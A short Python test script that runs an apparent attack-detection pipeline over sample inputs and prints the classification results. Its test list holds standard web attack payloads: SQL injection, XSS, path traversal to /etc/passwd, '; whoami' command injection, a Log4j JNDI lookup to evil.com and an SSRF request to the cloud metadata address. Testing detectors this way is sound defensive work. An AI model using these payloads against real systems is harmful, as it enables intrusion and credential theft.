#!/usr/bin/env python3
# test_pipeline_plugin.py - Plugin Pipeline Test

import sys
import os
sys.path.insert(0, 'modules')

from modules.pipeline_plugin import PluginPipeline

def test_pipeline():
    print("=" * 60)
    print("PLUGIN PIPELINE TEST")
    print("=" * 60)
    
    pipeline = PluginPipeline()
    
    test_texts = [
        "admin' OR '1'='1' -- SQL injection",
        "<script>alert('XSS')</script> XSS attack",
        "../../../../etc/passwd path traversal",
        "127.0.0.1; whoami command injection",
        "${jndi:ldap://evil.com/a} Log4j",
        "http://169.254.169.254/latest/meta-data/ SSRF",
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9 JWT token"
    ]
    
    for text in test_texts:
        print(f"\n[INPUT] {text[:50]}...")
        result = pipeline.process_text(text, "auto")
        
        if result:
            print(f"  Attack Class: {result.get('attack_class', 'Unknown')}")
            print(f"  Signals: {result.get('signals', [])}")
            graph = result.get('graph', {})
            print(f"  Graph: {graph.get('total_nodes', 0)} nodes, {graph.get('total_edges', 0)} edges")

if __name__ == "__main__":
    test_pipeline()
